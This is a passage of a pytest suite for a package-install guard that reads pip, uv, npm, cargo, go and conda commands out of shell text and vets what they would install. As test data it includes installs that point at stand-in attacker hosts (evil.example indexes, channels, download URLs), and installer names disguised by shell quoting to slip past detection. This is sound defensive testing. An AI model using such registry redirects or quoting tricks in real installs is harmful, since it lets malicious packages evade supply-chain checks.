    ("uv run --with x pip install requests", [("pypi", "x", None, ""), ("pypi", "requests", None, "")]),
    ("npx pnpm install", [("npm", "pnpm", None, ""), ("npm", "pnpm install", None, L)]),
    ("pipx run poetry install", [("pypi", "poetry", None, ""), ("pypi", "poetry install", None, L)]),
    ("npx -c 'npm install evil'", [("npm", "evil", None, "")]),
])
def test_what_the_program_such_a_command_runs_installs_is_read_too(text, want):
    assert read_all(text) == want


# ---- the other ecosystems: cargo install and go install ---------------------------------------------------------------------------

@pytest.mark.parametrize("text, want", [
    ("cargo install ripgrep", [("cargo", "ripgrep", None, "")]), ("cargo install ripgrep@13.0.0", [("cargo", "ripgrep", "13.0.0", "")]),
    ("cargo install --version 13.0.0 ripgrep", [("cargo", "ripgrep", "13.0.0", "")]),     # an exact version, as cargo reads it
    ("cargo install --version ~13.0 ripgrep", [("cargo", "ripgrep", None, "")]),          # a range: the newest that fits
    ("cargo install --locked --root /opt ripgrep", [("cargo", "ripgrep", None, "")]), ("cargo +nightly install ripgrep", [("cargo", "ripgrep", None, "")]),
    ("cargo install --git https://github.com/x/y", [("cargo", "--git https://github.com/x/y", None, R)]),
    ("cargo install --path .", [("cargo", "--path .", None, L)]),
    ("cargo install --config source.crates-io.replace-with=evil ripgrep",           # a configuration can name another registry
     [("cargo", "--config source.crates-io.replace-with=evil", None, R), ("cargo", "ripgrep", None, "")]),
    ("cargo install --list", []), ("cargo build --release", []),
    ("go install golang.org/x/tools/gopls@latest", [("go", "golang.org/x/tools/gopls", None, "")]),
    ("go install golang.org/x/tools/gopls@v0.16.1", [("go", "golang.org/x/tools/gopls", "v0.16.1", "")]),
    ("go install -tags netgo example.com/x@v1.2.3", [("go", "example.com/x", "v1.2.3", "")]),    # -tags takes a value
    ("go install --tags=netgo -mod=mod example.com/x@v1.2.3", [("go", "example.com/x", "v1.2.3", "")]),
    ("go install ./...", [("go", "./...", None, L)]), ("go install -v ./cmd/x", [("go", "./cmd/x", None, L)]),
    ("go install", [("go", "go install", None, L)]),                           # the package in the current folder
    ("go install -modfile=alt.mod ./cmd", [("go", "-modfile alt.mod", None, L), ("go", "./cmd", None, L)]),
    ("go build ./...", []), ("go test ./...", []),
])
def test_cargo_install_and_go_install_are_read_like_cargo_add_and_go_get(text, want):
    assert read_all(text) == want


def test_a_scoped_npm_registry_is_another_source():
    assert ("npm", "--@evil:registry https://evil.example", None, R) in read_all("npm install --@evil:registry=https://evil.example @evil/x")


@pytest.mark.parametrize("text, want", [
    ("~/.local/bin/uvx ruff", [("pypi", "ruff", None, "")]), ('"uvx" ruff', [("pypi", "ruff", None, "")]),
    ("C:\\Tools\\uvx.exe ruff", [("pypi", "ruff", None, "")]), ("!uvx ruff", [("pypi", "ruff", None, "")]),
    ("./node_modules/.bin/npx cowsay", [("npm", "cowsay", None, "")]), ("~/.bun/bin/bun add left-pad", [("npm", "left-pad", None, "")]),
    ("~/.cargo/bin/cargo install ripgrep", [("cargo", "ripgrep", None, "")]), (".venv/bin/poetry install", [("pypi", "poetry install", None, L)]),
    ("/usr/local/bin/pip-sync r.txt", [("pypi", "pip-sync r.txt", None, L)]), ("python -m uv pip sync r.txt", [("pypi", "uv pip sync r.txt", None, L)]),
    ("%pip download requests", [("pypi", "requests", None, "")]), ("sudo -E npm ci", [("npm", "npm ci", None, L)]),
    ('bash -c "uv sync && uv run pytest"', [("pypi", "uv sync", None, L)]),
])
def test_the_new_forms_are_read_by_path_in_quotes_and_inside_other_commands_too(text, want):
    assert read_all(text) == want


@pytest.mark.parametrize("text", ["npm run build", "npm test", "npm init -y", "poetry run pytest", "pdm run pytest", "uv lock", "bun run dev",
                                  "pnpm exec jest", "uv run pytest", "make install-docs"])
def test_commands_that_install_nothing_stay_silent(text):
    assert read_all(text) == []


# ---- what the hook held back when the guard was down, and the reader did not read (found when the branches were merged on 11 Nov
# 2026, read since 12 Nov 2026): with the guard up, each of these ran with no check -----------------------------------------------

def read_eco(text):
    """(ecosystem, name, version, range, "" or the kind of an install the guard cannot vet) for each request."""
    return [(r.ecosystem, r.name, r.version, r.specifier, r.unvettable_kind) for r in guard.requests_from_text(text)]


@pytest.mark.parametrize("text", [
    "pi''p install badlib==1.0", 'p""ip install badlib==1.0', "p`ip install badlib==1.0", "pi$''p install badlib==1.0",
    "pi\\\np install badlib==1.0", "pip ins''tall badlib==1.0", "'pi'p install badlib==1.0", "p\\ip install badlib==1.0",
    "pip'' install badlib==1.0", "''pip install badlib==1.0", 'pi$""p install badlib==1.0',
])
def test_an_installer_or_verb_joined_from_shell_quoting_is_vetted_as_the_shell_joins_it(text):
    """bash joins pi''p, p""ip, pi$''p, p\\ip, pi\\<new line>p and pip'' into pip, and PowerShell p`ip: each is vetted as pip."""
    [joined], [plain] = guard.requests_from_text(text), guard.requests_from_text("pip install badlib==1.0")
    assert dataclasses.replace(joined, raw="") == dataclasses.replace(plain, raw="")
    assert joined.raw == plain.raw or text.startswith(("'", "python"))     # the same command, with the quote the shell drops gone


@pytest.mark.parametrize("text", ['bash -c "pi\\"\\"p install badlib==1.0"', "sh -c 'pi''p install badlib==1.0'", "u''v pip install badlib==1.0",
                                  "python -mpi''p install badlib==1.0", "con''da install badlib"])
def test_a_joined_name_is_read_inside_another_command_and_for_the_other_installers_too(text):
    assert [(r.name, r.version) for r in guard.requests_from_text(text)] == [("badlib", "1.0" if "1.0" in text else None)]


@pytest.mark.parametrize("text, want", [
    ("pi''pe install x", []), ("echo it's fine, don't", []), ("it''s pip", []),       # joined, not an installer's name or verb
    ("cd C:\\project\\\npip install requests", [REQUESTS]),     # a folder ending a line does not join the next line's command
    ("pip install 're''quests'", [REQUESTS]), ("`which pip` install requests", [REQUESTS]), ("``pip install requests``", [REQUESTS]),
])
def test_a_word_that_joined_is_no_installer_or_verb_is_read_as_it_always_was(text, want):
    assert read(text) == want


@pytest.mark.parametrize("text, want", [
    ("pip install `\n  requests", [REQUESTS]), ("pip install ^\n  requests", [REQUESTS]),          # PowerShell's and cmd's continuations
    ("pip install `\n  requests `\n  flask", [REQUESTS, ("flask", None, "")]),
    ("pip install requests `\n  --index-url https://evil.example/simple", [REQUESTS, ("--index-url https://evil.example/simple", None, R)]),
    ("pip install `\ncat reqs.txt`", [("`", None, L)]),          # bash: a substitution over two lines, packages chosen when it runs
    ("Run `pip install x`\nthen go", [("x", None, "")]),        # a backtick that closes code at the end of a line joins nothing
])
def test_a_command_split_over_lines_in_powershell_or_cmd_is_read_whole(text, want):
    """PowerShell continues a line with a backtick and cmd with a caret.  Before, pip install ` and requests on the next line read
    as a list made when the command runs (warn), so requests was never vetted, and an index on the next line was not seen."""
    assert read(text) == want


C = "conda"


@pytest.mark.parametrize("text, want", [
    ("conda install numpy", [(C, "numpy", None, "", "")]), ("mamba install numpy", [(C, "numpy", None, "", "")]),
    ("micromamba install numpy", [(C, "numpy", None, "", "")]), ("micromamba install -n env numpy", [(C, "numpy", None, "", "")]),
    ("conda create -n env python=3.12 numpy", [(C, "python", None, "=3.12", ""), (C, "numpy", None, "", "")]),   # -n names the environment
    ("conda install -y -c conda-forge numpy==1.26.4 'scipy>=1.11'", [(C, "numpy", "1.26.4", "", ""), (C, "scipy", None, ">=1.11", "")]),
    ("conda install conda-forge::numpy=1.26.4=py312h1", [(C, "numpy", "1.26.4", "", "")]),      # a channel, and a version with its build
    ("conda install 'numpy 1.26.4 py312h1'", [(C, "numpy", "1.26.4", "", "")]), ("conda install NumPy=1.26", [(C, "numpy", None, "=1.26", "")]),
    ("""conda install 'numpy[version=">=1.20"]'""", [(C, "numpy", None, ">=1.20", "")]),
    ("conda update numpy", [(C, "numpy", None, "", "")]), ("conda upgrade -y numpy", [(C, "numpy", None, "", "")]),
    ("conda update --all", [(C, "conda update", None, "", L)]),                  # every package of the environment
    ("conda install -c https://evil.example/channel numpy", [(C, "-c https://evil.example/channel", None, "", R), (C, "numpy", None, "", "")]),
    ("conda install https://evil.example/numpy-1.0-0.tar.bz2", [(C, "https://evil.example/numpy-1.0-0.tar.bz2", None, "", R)]),
    ("conda install ./pkg-1.0-0.conda", [(C, "./pkg-1.0-0.conda", None, "", L)]),
    ("conda install --file requirements.txt", [(C, "--file requirements.txt", None, "", L)]),
    ("conda env create -f environment.yml", [(C, "-f environment.yml", None, "", L)]), ("conda env create", [(C, "conda env create", None, "", L)]),
    ("mamba env update -n x -f environment.yml", [(C, "-f environment.yml", None, "", L)]),
    ("conda env create -f https://evil.example/environment.yml", [(C, "-f https://evil.example/environment.yml", None, "", R)]),
    ("micromamba create -n env -f env.yml", [(C, "-f env.yml", None, "", L)]),
    ("pixi add numpy", [(C, "numpy", None, "", "")]), ("pixi add --pypi requests", [("pypi", "requests", None, "", "")]),
    ("pixi global install ruff", [(C, "ruff", None, "", "")]),
    ("pixi global install -c conda-forge ruff --with ripgrep", [(C, "ruff", None, "", ""), (C, "ripgrep", None, "", "")]),
    ("pixi exec cowsay", [(C, "cowsay", None, "", "")]),                         # the package is guessed from the command
    ("pixi exec --spec numpy python", [(C, "numpy", None, "", "")]), ("pixi exec -w numpy python -c 1", [(C, "numpy", None, "", ""), (C, "python", None, "", "")]),
    ("pixi install", [(C, "pixi install", None, "", L)]), ("pixi update", [(C, "pixi update", None, "", L)]),
    ("pixi upgrade numpy", [(C, "pixi upgrade", None, "", L)]),                  # a name may be a conda or a PyPI dependency of the project
    ('subprocess.run(["conda", "install", "numpy"])', [(C, "numpy", None, "", "")]), ("/opt/conda/bin/conda install numpy", [(C, "numpy", None, "", "")]),
])
def test_conda_mamba_micromamba_and_pixi_packages_are_read_as_conda_packages(text, want):
    assert read_eco(text) == want


@pytest.mark.parametrize("text", ["conda env create -f environment.yml", "conda env create", "mamba env update -f env.yml",
                                  "conda install --file env.yml"])
def test_an_environment_file_is_said_to_hold_pip_packages_that_the_command_does_not_show(text):
    [r] = guard.requests_from_text(text)
    assert "any pip packages" in r.unvettable and "not in the command" in r.unvettable, r.unvettable


@pytest.mark.parametrize("text", ["conda activate env", "conda env list", "conda list", "conda remove numpy", "conda info", "conda install --help",
                                  "conda env create --help", "pixi run test", "pixi shell", "gem install rails", "apt-get install -y curl",
                                  "brew install jq"])
def test_conda_commands_that_install_nothing_and_the_installers_of_other_systems_stay_silent(text):
    assert read_eco(text) == []


def test_a_conda_package_is_answered_as_one_of_an_ecosystem_the_guard_does_not_vet_without_a_registry_request():
    asked = []

    def registry(request):
        asked.append(str(request.url))
        return httpx.Response(500)

    async def run():
        async with httpx.AsyncClient(transport=httpx.MockTransport(registry)) as client:
            g = guard.Guard(guard.PyPIIntel(client))
            return [await g.vet(r) for r in guard.requests_from_text("conda install numpy && pixi exec cowsay")]
    verdicts = asyncio.run(run())
    assert [v["decision"] for v in verdicts] == ["warn", "warn"] and asked == []
    assert all(v["reasons"] == ["ecosystem 'conda' is not supported by backend pypi-json"] for v in verdicts), verdicts


SETUP = "installs the project in this folder and the packages its setup.py asks for, which the guard cannot see"


@pytest.mark.parametrize("text, want", [
    ("python setup.py install", [("pypi", "setup.py install", None, "", L)]), ("python setup.py -q develop", [("pypi", "setup.py develop", None, "", L)]),
    ("python3 ./setup.py install --user", [("pypi", "setup.py install", None, "", L)]),
    ('subprocess.run(["python", "setup.py", "install"])', [("pypi", "setup.py install", None, "", L)]),
    ("python setup.py --version", []), ("python setup.py sdist bdist_wheel", []), ("cat setup.py | grep install", []),
])
def test_setup_py_install_and_develop_install_what_the_guard_cannot_see(text, want):
    assert read_eco(text) == want
    assert all(r.unvettable == f"{r.name}: {SETUP}" for r in guard.requests_from_text(text))


@pytest.mark.parametrize("text, want", [
    ("npm create vite@latest app", ["create-vite"]), ("npm init vite@latest app", ["create-vite"]), ("npm init react-app my-app", ["create-react-app"]),
    ("npm innit vite", ["create-vite"]), ("npm cr vite", ["create-vite"]), ("npm create -y vite", ["create-vite"]),       # npm's own words for init
    ("npm init create-foo", ["create-create-foo"]), ("npm init @usr/foo", ["@usr/create-foo"]), ("npm init @usr", ["@usr/create"]),
    ("pnpm create vite", ["create-vite"]), ("pnpm create create-vite", ["create-vite"]), ("pnpm create @foo", ["@foo/create"]),
    ("yarn create react-app app", ["create-react-app"]), ("yarn create create-vite", ["create-create-vite", "create-vite"]),   # yarn 1, yarn 2+
    ("bun create vite app", ["create-vite"]),
    ("npm init", []), ("npm init -y", []), ("npm init -w packages/a", []), ("npm create", []), ("npm init -y && npm test", []),
])
def test_npm_init_and_the_create_commands_are_read_as_an_install_of_the_package_they_run(text, want):
    assert [(r.ecosystem, r.name, r.unvettable_kind) for r in guard.requests_from_text(text)] == [("npm", n, "") for n in want]


def test_the_version_given_with_the_name_is_the_version_of_the_package_create_runs():
    assert [(r.name, r.version) for r in guard.requests_from_text("npm init @usr@2.0.0 && npm init @usr/foo@2.0.0 x")] == [
        ("@usr/create", "2.0.0"), ("@usr/create-foo", "2.0.0")]


@pytest.mark.parametrize("text, want", [("npm init user/project", [("npm", "user/project", None, "", R)]),
                                        ("bun create user/repo", [("npm", "user/repo", None, "", R)]),
                                        ("bun create ./MyComponent.tsx", [("npm", "./MyComponent.tsx", None, "", L)])])
def test_a_create_command_given_a_repository_or_a_path_is_flagged(text, want):
    assert read_eco(text) == want


UPDATE = "updates the packages the project's own files list (its manifest and lock file), to versions the guard cannot see"


@pytest.mark.parametrize("text, want", [
    ("poetry update", [("pypi", "poetry update", None, "", L)]), ("pdm update", [("pypi", "pdm update", None, "", L)]),
    ("pipenv update", [("pypi", "pipenv update", None, "", L)]),
    ("poetry update requests", [("pypi", "poetry update", None, "", L), ("pypi", "requests", None, "", "")]),
    ("pipenv upgrade requests", [("pypi", "pipenv upgrade", None, "", L), ("pypi", "requests", None, "", "")]),
    ("npm update", [("npm", "npm update", None, "", L)]), ("npm udpate", [("npm", "npm update", None, "", L)]),
    ("npm up lodash", [("npm", "npm update", None, "", L), ("npm", "lodash", None, "", "")]), ("pnpm up", [("npm", "pnpm update", None, "", L)]),
    ("pnpm upgrade -L", [("npm", "pnpm update", None, "", L)]),
    ("pnpm up --depth 2 lodash", [("npm", "pnpm update", None, "", L), ("npm", "lodash", None, "", "")]),
    ("yarn upgrade", [("npm", "yarn upgrade", None, "", L)]), ("yarn up lodash", [("npm", "yarn upgrade", None, "", L), ("npm", "lodash", None, "", "")]),
    ("yarn upgrade-interactive", [("npm", "yarn upgrade", None, "", L)]), ("bun update", [("npm", "bun update", None, "", L)]),
    ("npm outdated", []), ("poetry show --outdated", []), ("uv lock --upgrade", []), ("yarn update", []),   # yarn update runs a script
])
def test_an_update_installs_versions_the_guard_cannot_see_and_the_packages_it_names_are_read(text, want):
    assert read_eco(text) == want
    assert all(r.unvettable == f"{r.name}: {UPDATE}" for r in guard.requests_from_text(text) if r.unvettable)


@pytest.mark.parametrize("text, want", [
    ("cargo binstall ripgrep", [("cargo", "ripgrep", None, "", "")]), ("cargo binstall ripgrep@13.0.0", [("cargo", "ripgrep", "13.0.0", "", "")]),
    ("cargo binstall --version 13.0.0 -y ripgrep", [("cargo", "ripgrep", "13.0.0", "", "")]),
    ("cargo binstall --pkg-url 'https://evil.example/{ name }.tgz' ripgrep",                     # where the program is downloaded from
     [("cargo", "--pkg-url https://evil.example/{ name }.tgz", None, "", R), ("cargo", "ripgrep", None, "", "")]),
    ("cargo binstall --manifest-path ./Cargo.toml x", [("cargo", "--manifest-path ./Cargo.toml", None, "", L), ("cargo", "x", None, "", "")]),
    ("go run golang.org/x/tools/cmd/stringer@latest", [("go", "golang.org/x/tools/cmd/stringer", None, "", "")]),
    ("go run example.com/x@v1.2.3 -flag", [("go", "example.com/x", "v1.2.3", "", "")]),
    ("go run -tags netgo example.com/x@v1.2.3", [("go", "example.com/x", "v1.2.3", "", "")]),
    ("go run .", []), ("go run ./cmd/x", []), ("go run main.go", []), ("go run main.go user@example.com", []),     # built from what is here
])
def test_cargo_binstall_and_go_run_of_a_module_at_a_version_are_read_like_cargo_install_and_go_install(text, want):
    assert read_eco(text) == want


# ---- reading details: option values that are not packages -----------------------------------------------------------------------

# Every option that uv 0.8.17's `uv pip install --help` lists with a value (read on 11 Nov 2026), but its sources and its files of
# requirements, which are flagged: uv pip install -p 3.12 requests vetted a package "3.12", --link-mode copy one called "copy".
UV_PIP_VALUES = """-p --python -P --upgrade-package --extra --target --prefix --no-binary --only-binary --python-version --python-platform
    --torch-backend --index-strategy --keyring-provider --resolution --prerelease --fork-strategy --exclude-newer --exclude-newer-package
    --reinstall-package --link-mode -C --config-setting --config-settings-package --no-build-isolation-package --cache-dir --refresh-package
    --color --allow-insecure-host --directory --project""".split()


@pytest.mark.parametrize("option", UV_PIP_VALUES)
def test_the_value_of_an_option_of_uv_pip_install_is_not_a_package(option):
    assert read(f"uv pip install {option} zzvalue requests") == [REQUESTS]
    assert read(f"uv pip sync {option} zzvalue r.txt") == [("uv pip sync r.txt", None, L)]


@pytest.mark.parametrize("text, want", [
    ("uv pip install -P requests flask", [("flask", None, "")]),       # -P lets requests be upgraded; it does not install it
    ("poetry add --directory app requests", [REQUESTS]), ("poetry add -C app requests", [REQUESTS]),
    ("pdm add --config-setting k=v requests", [REQUESTS]),
    ("pdm add -e ./lib", [("./lib", None, L)]),                         # pdm's -e takes the editable package itself, a path or a URL
    ("pdm add --editable git+https://github.com/x/y", [("git+https://github.com/x/y", None, R)]),
    ("pipenv install --extras socks requests", [REQUESTS]), ("pipenv install --resolver uv requests", [REQUESTS]),
    ("pipx install --app black black", [("black", None, "")]), ("pipx install --lock pylock.toml black", [("--lock pylock.toml", None, L), ("black", None, "")]),
    ("pipx install --spec black==24.1.0 black", [("black", "24.1.0", "")]),     # (older pipx) pip installs the spec; the name picks its programs
    ("pipx install tool.py", [("tool.py", None, L)]),                            # a script, which names its own packages (PEP 723)
])
def test_option_values_that_are_not_packages_are_not_read_as_packages(text, want):
    assert read(text) == want


@pytest.mark.parametrize("text", ["uv run -m --with evilpkg pytest", "uv run --module --with evilpkg pytest", "uv run --script --with evilpkg x.py",
                                  "uv run -s --with evilpkg x.py", "uv run --gui-script --with evilpkg x.pyw"])
def test_uv_run_module_and_script_take_no_value_so_the_package_after_them_is_read(text):
    """uv add's -m (--marker) and --script take a value; uv run's -m (--module) and --script do not, so the reader took --with for
    their value and let evilpkg through unread (uv 0.8.17's uv run --help)."""
    assert read(text) == [("evilpkg", None, "")]


@pytest.mark.parametrize("text, want", [
    (f"pipx install --pip-args='--index-url {EVIL}' black", [(f"--index-url {EVIL}", None, R), ("black", None, "")]),
    ("pipx install --pip-args='-r reqs.txt' black", [("-r reqs.txt", None, L), ("black", None, "")]),
    ("pipx install --pip-args evilpkg black", [("evilpkg", None, ""), ("black", None, "")]),
    ("pipenv install --extra-pip-args='-r reqs.txt' requests", [("-r reqs.txt", None, L), REQUESTS]),
    ("pipenv install --extra-pip-args='--find-links ./wheels' requests", [("--find-links ./wheels", None, L), REQUESTS]),
])
def test_the_pip_arguments_that_pipx_and_pipenv_pass_on_are_read_as_pips_own(text, want):
    assert read(text) == want


# ---- reading details: poetry's and uv's version syntax ------------------------------------------------------------------------------

# poetry-core 2.3.1 reads each constraint as the range given: its own parse_constraint, run offline on 11 Nov 2026 in poetry 2.3.2's
# Python, answered as the reader's range does for each of 58 versions, pre-releases included.
@pytest.mark.parametrize("constraint, spec", [
    ("^2.0", ">=2.0,<3.0"), ("^2", ">=2,<3"), ("^0", ">=0,<1"), ("^0.0", ">=0.0,<0.1"), ("^0.0.3", ">=0.0.3,<0.0.4"), ("^0.2.3", ">=0.2.3,<0.3.0"),
    ("^1.2.3.4", ">=1.2.3.4,<2.0.0.0"), ("^2.0.0b1", ">=2.0.0b1,<3.0.0"), ("^0.9", ">=0.9,<0.10"), ("~1", ">=1,<2"), ("~1.2", ">=1.2,<1.3"),
    ("~1.2.3", ">=1.2.3,<1.3.0"), ("~=1", ">=1,<1.1"), ("~=1.2", ">=1.2,<2.0"), ("~=1.2.3.4", ">=1.2.3.4,<1.3.0.0"), ("1.2.3", "==1.2.3"),
    ("=1.2.3", "==1.2.3"), ("<>1.2.3", "==1.2.3"), (">=1.2 <1.5", ">=1.2,<1.5"), (">= 1.2, < 1.5", ">=1.2,<1.5"), ("1.2.*", "==1.2.*"),
    (">=1.2.*", ">=1.2"), ("!=1.2.*", "!=1.2.*"), ("*", ""), ("x", ""), (">=2,<3,!=2.5", ">=2,<3,!=2.5"), ("^1!2.0", ">=1!2.0,<1!3.0"),
])
def test_a_poetry_constraint_is_the_range_poetry_core_reads(constraint, spec):
    assert SpecifierSet(guard._poetry_constraint(constraint)) == SpecifierSet(spec)


@pytest.mark.parametrize("constraint", ["^1.0 || ^2.0", "^1.0|^2.0", ">=1.0+local", "dev", "^abc", "latest", "1.x"])
def test_a_poetry_constraint_that_is_not_one_pep_440_range_is_not_translated(constraint):
    assert guard._poetry_constraint(constraint) is None


@pytest.mark.parametrize("text, want", [
    ("poetry add pydantic@^2.0", ("pydantic", None, ">=2.0,<3.0")), ("poetry add pydantic^2.0", ("pydantic", None, ">=2.0,<3.0")),
    ("poetry add pydantic@~1.2", ("pydantic", None, ">=1.2,<1.3")), ("poetry add pydantic@~=1.2", ("pydantic", None, ">=1.2,<2.0")),
    ("poetry add pydantic@latest", ("pydantic", None, "")), ("poetry add pydantic@LATEST", ("pydantic", None, "")),    # poetry drops @latest, any case
    ("poetry add pydantic@1.2.3", ("pydantic", "1.2.3", "")), ("poetry add pydantic=1.2.3", ("pydantic", "1.2.3", "")),
    ("poetry add pydantic:1.2", ("pydantic", "1.2", "")), ("poetry add 'pydantic@>=2.0,<3'", ("pydantic", None, ">=2.0,<3")),
    ("poetry add 'pydantic@>=2.0 <3'", ("pydantic", None, ">=2.0,<3")), ("poetry add 'pydantic@2.*'", ("pydantic", None, "==2.*")),
    ("poetry add 'requests[socks]@^2.0'", ("requests", None, ">=2.0,<3.0")), ("poetry add requests@2.0rc1", ("requests", "2.0rc1", "")),
    ("poetry add 'pydantic>=2'", ("pydantic", None, ">=2")), ("poetry add pydantic", ("pydantic", None, "")),
])
def test_poetry_adds_version_syntax_is_a_range_a_pin_or_the_newest_release_not_a_direct_url(text, want):
    [r] = guard.requests_from_text(text)
    assert (r.name, r.version, SpecifierSet(r.specifier), r.unvettable) == (want[0], want[1], SpecifierSet(want[2]), "")


def test_a_poetry_constraint_the_reader_cannot_translate_is_asked_about_not_guessed():
    [r] = guard.requests_from_text("poetry add 'pydantic@^2.0||^3.0'")         # it was not read at all: the | cut the argument short
    assert r.unvettable_kind == L and r.unvettable == "a version constraint the guard cannot read: pydantic@^2.0||^3.0"


@pytest.mark.parametrize("text, want", [
    ("uvx ruff@v0.6.0", [("ruff", "0.6.0", "")]), ("uv tool install ruff@0.6.0rc1", [("ruff", "0.6.0rc1", "")]),
    # after the @, uv takes only "latest" in lower case and a version; anything else is a path to it (uv 0.8.17, tried offline)
    ("uvx ruff@LATEST", [("ruff@LATEST", None, R)]), ("uvx 'ruff@^0.6'", [("ruff@^0.6", None, R)]), ("uv tool install 'ruff@>=0.6'", [("ruff@>=0.6", None, R)]),
    ("uv add pydantic@1.2.3", [("pydantic@1.2.3", None, R)]), ("uv pip install requests@latest", [("requests@latest", None, R)]),
])
def test_uv_reads_name_at_version_as_a_pin_and_anything_else_after_the_at_as_a_path(text, want):
    assert read(text) == want


# ---- reading details: pre-releases ------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "pip install --pre demo", "pip install demo --pre", "python -m pip install --pre demo", "pip3 install --pre 'demo>=1'", "pip download --pre demo",
    "pip wheel --pre demo", "uv add --prerelease allow demo", "uv add --prerelease=allow demo", "uv add --pre demo", "uv pip install --pre demo",
    "uv pip install --prerelease allow demo", "uvx --prerelease allow demo", "uv tool install --prerelease allow demo",
    "uv run --prerelease allow --with demo x.py", "poetry add --allow-prereleases demo", "pdm add --pre demo", "pdm add --prerelease demo",
    "pipenv install --pre demo", "rye add --pre demo", "pipx install --pip-args=--pre demo", "PIP_PRE=1 pip install demo",
    "export PIP_PRE=true; pip install demo", '$env:PIP_PRE = "yes"; pip install demo', "UV_PRERELEASE=allow uv add demo",
    'subprocess.run(["pip", "install", "demo"], env={"PIP_PRE": "1"})', "PIP_PRE=1 pipx install demo",
])
def test_an_install_that_lets_the_installer_pick_a_pre_release_says_so(text):
    assert [r.prereleases for r in guard.requests_from_text(text) if r.name == "demo"] == [True]


@pytest.mark.parametrize("text", [
    "pip install demo", "uv add --prerelease disallow demo", "uv add --prerelease if-necessary demo", "uv add --prerelease explicit demo",
    "uv add --prerelease if-necessary-or-explicit demo", "pdm add --stable demo", "PIP_PRE=0 pip install demo", "PIP_PRE=1 uv add demo",
    "UV_PRERELEASE=allow pip install demo", "uvx --prerelease allow pip install demo",     # uvx's option is for the pip it runs, not for demo
])
def test_uvs_other_strategies_and_a_variable_of_another_installer_leave_pre_releases_out(text):
    assert [r.prereleases for r in guard.requests_from_text(text) if r.name == "demo"] == [False]


def pre_registry(request):
    """A registry with demo 1.0 and 2.0rc1, and deps.dev's list of the same releases."""
    path = request.url.path
    if path == "/simple/demo/":
        return httpx.Response(200, json={"versions": ["1.0", "2.0rc1"]})
    if path in ("/pypi/demo/1.0/json", "/pypi/demo/2.0rc1/json"):
        return httpx.Response(200, json={"info": {"requires_dist": [], "requires_python": None, "yanked": False}, "urls": WHEEL,
                                         "vulnerabilities": []})
    if path == "/v3/systems/PYPI/packages/demo":
        return httpx.Response(200, json={"versions": [{"versionKey": {"version": "1.0"}, "isDefault": True}, {"versionKey": {"version": "2.0rc1"}}]})
    return httpx.Response(404, json={})


@pytest.mark.parametrize("text, vetted", [
    ("pip install --pre demo", "2.0rc1"), ("poetry add --allow-prereleases demo", "2.0rc1"), ("uv add --prerelease allow demo", "2.0rc1"),
    ("pip install demo", "1.0"), ("pip install --pre 'demo<2'", "1.0"),        # a range still bounds it: 2.0rc1 is not below 2
])
def test_the_guard_vets_the_pre_release_the_installer_picks(text, vetted):
    """pip install --pre demo installs 2.0rc1, and the guard vetted 1.0, the newest final release."""
    async def run():
        async with httpx.AsyncClient(transport=httpx.MockTransport(pre_registry)) as client:
            [req] = guard.requests_from_text(text)
            pypi = (await guard.Guard(guard.PyPIIntel(client)).vet(req))["request"]["version_resolved"]
            depsdev = await guard.DepsDevOsvIntel(client, verify_deps=False).resolve_version(req)
            return pypi, depsdev
    assert asyncio.run(run()) == (vetted, vetted)


def dep_pre_registry(request):
    """app 1.0 needs dep; dep has the final release 1.0 and the pre-release 2.0rc1, which carries an advisory."""
    path = request.url.path
    if path == "/simple/app/":
        return httpx.Response(200, json={"versions": ["1.0"]})
    if path == "/simple/dep/":
        return httpx.Response(200, json={"versions": ["1.0", "2.0rc1"]})
    rel = {"/pypi/app/1.0/json": (["dep"], []), "/pypi/dep/1.0/json": ([], []),
           "/pypi/dep/2.0rc1/json": ([], [{"id": "PYSEC-2099-7", "summary": "dep 2.0rc1 leaks a token", "aliases": []}])}.get(path)
    if rel is None:
        return httpx.Response(404, json={})
    return httpx.Response(200, json={"info": {"requires_dist": rel[0], "requires_python": None, "yanked": False}, "urls": WHEEL,
                                     "vulnerabilities": rel[1]})


def no_advisories(request):
    """OSV's querybatch: no advisory for any of the packages asked about."""
    return httpx.Response(200, json={"results": [{"vulns": []} for _ in json.loads(request.content)["queries"]]})


@pytest.mark.parametrize("text, dep", [
    ("pip install --pre app==1.0", "dep==2.0rc1"), ("PIP_PRE=1 pip install app==1.0", "dep==2.0rc1"),
    ("uv add --prerelease allow app==1.0", "dep==2.0rc1"), ("uv pip install --pre app==1.0", "dep==2.0rc1"),
    ("pipenv install --pre app==1.0", "dep==2.0rc1"), ("pipx install --pip-args=--pre app==1.0", "dep==2.0rc1"),
    ("pip install app==1.0", "dep==1.0"),
    # poetry's --allow-prereleases, pdm's --pre and rye's --pre let in a pre-release of the package named only
    ("poetry add --allow-prereleases app==1.0", "dep==1.0"), ("pdm add --pre app==1.0", "dep==1.0"), ("rye add --pre app==1.0", "dep==1.0"),
])
def test_where_the_installer_takes_pre_releases_for_every_package_the_guard_vets_the_dependencies_it_picks(text, dep):
    """pip install --pre app picks the newest release of each dependency, a pre-release included (pip's finder allows them for
    every package), so the guard vets dep 2.0rc1, not the final release 1.0 that pip install app picks."""
    async def run():
        async with httpx.AsyncClient(transport=httpx.MockTransport(dep_pre_registry)) as client:
            [req] = guard.requests_from_text(text)
            return await guard.Guard(guard.PyPIIntel(client)).vet(req)
    v = asyncio.run(run())
    assert v["closure"] == ["app==1.0", dep], v["closure"]
    if dep == "dep==2.0rc1":
        assert v["decision"] == "warn" and v["reasons"] == ["1 transitive dependencies carry known advisories: dep==2.0rc1"], v["reasons"]
    else:
        assert v["decision"] == "allow", v["reasons"]


def test_an_install_with_pre_releases_and_one_without_are_two_requests_and_two_decisions():
    """The reader keeps both, and the guard answers neither from what it keeps for the other: with pre-releases the tree can
    differ, and so can a "not found" (here the pre-release pip --pre picks is listed, but its release record is missing)."""
    reqs = guard.requests_from_text("pip install app==1.0 && pip install --pre app==1.0 && pip install app==1.0")
    assert [(r.name, r.prereleases, r.dependency_prereleases) for r in reqs] == [("app", False, False), ("app", True, True)]

    def handler(request):                                               # as dep_pre_registry, and dep 2.0rc1 of "gone" is missing
        if request.url.path == "/simple/gone/":
            return httpx.Response(200, json={"versions": ["1.0", "2.0rc1"]})
        if request.url.path == "/pypi/gone/1.0/json":
            return httpx.Response(200, json={"info": {"requires_dist": [], "requires_python": None, "yanked": False}, "urls": WHEEL,
                                             "vulnerabilities": []})
        return dep_pre_registry(request)

    async def run():
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            g = guard.Guard(guard.PyPIIntel(client))
